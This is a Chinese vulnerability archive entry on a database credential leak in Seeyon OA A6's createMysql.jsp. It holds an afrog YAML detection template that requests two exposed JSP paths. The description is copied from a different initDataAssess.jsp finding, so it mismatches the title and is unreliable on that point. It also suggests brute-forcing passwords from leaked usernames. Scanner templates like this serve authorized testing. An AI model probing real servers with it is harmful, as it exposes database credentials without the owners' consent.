---
title: 'seeyon-a6-createmysql-disclosure: 致远OA A6 createMysql.jsp 数据库敏感信息泄露'
cve: ''
severity: 中危
type: ''
vendor: 致远
product: 致远OA A6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-a6-createmysql-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/KpEXRQd-9fMxF9v2Na6C4ehSiamNXP5CKRxT9uxzInNaRPvF9CDmyH0FTngSAbUB32l1jcpb8KsoPQp74Z2eBCxEKLhZWrUqIhEmNvhgXRuzhZzRkElY3s1f3LQ1Aseaw0dAmAZzFqzSvGux83o
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A6-createMysql.jsp-%E6%95%B0%E6%8D%AE%E5%BA%93%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://www.hackjie.com/docs/3303.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%EF%BC%88%E4%B8%80%EF%BC%89/
- https://vulners.com/seebug/SSV:89420
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA%20A6%20createMysql.jsp%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://cloud.tencent.com/developer/article/2437232
- https://cn-sec.com/archives/1461819.html
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20createMysql.jsp%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md?hash=6b2qz0V8
---

# seeyon-a6-createmysql-disclosure: 致远OA A6 createMysql.jsp 数据库敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KpEXRQd-9fMxF9v2Na6C4ehSiamNXP5CKRxT9uxzInNaRPvF9CDmyH0FTngSAbUB32l1jcpb8KsoPQp74Z2eBCxEKLhZWrUqIhEmNvhgXRuzhZzRkElY3s1f3LQ1Aseaw0dAmAZzFqzSvGux83o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：致远OA A6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

致远OA A6 initDataAssess.jsp 存在用户敏感信息泄露,可以通过得到的用户名爆破用户密码进入后台进一步攻击title="致远A8+协同管理软件.A6"

## PoC

```yaml
id: seeyon-a6-createmysql-disclosure

info:
  name: 致远OA A6 createMysql.jsp 数据库敏感信息泄露
  author: zan8in
  severity: medium
  description: |
    致远OA A6 initDataAssess.jsp 存在用户敏感信息泄露,可以通过得到的用户名爆破用户密码进入后台进一步攻击
    title="致远A8+协同管理软件.A6"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20initDataAssess.jsp%20%E7%94%A8%E6%88%B7%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.html

rules:
  r0:
    request:
      method: GET
      path: /yyoa/createMysql.jsp
    expression: response.status == 200 && response.body.bcontains(b'localhost') && response.body.bcontains(b'root') && response.body.bcontains(b'debugger')
  r1:
    request:
      method: GET
      path: /yyoa/ext/createMysql.jsp
    expression: response.status == 200 && response.body.bcontains(b'localhost') && response.body.bcontains(b'root') && response.body.bcontains(b'debugger')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_seeyon-a6-createmysql-disclosure-致远oa-a6-createmysql-jsp-数据库敏感信息泄露.yaml`](../../pocs/2025/2025_seeyon-a6-createmysql-disclosure-致远oa-a6-createmysql-jsp-数据库敏感信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-a6-createmysql-disclosure.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A6-createMysql.jsp-%E6%95%B0%E6%8D%AE%E5%BA%93%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://www.hackjie.com/docs/3303.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%EF%BC%88%E4%B8%80%EF%BC%89/
- https://vulners.com/seebug/SSV:89420
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA%20A6%20createMysql.jsp%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://cloud.tencent.com/developer/article/2437232
- https://cn-sec.com/archives/1461819.html
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20createMysql.jsp%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md?hash=6b2qz0V8
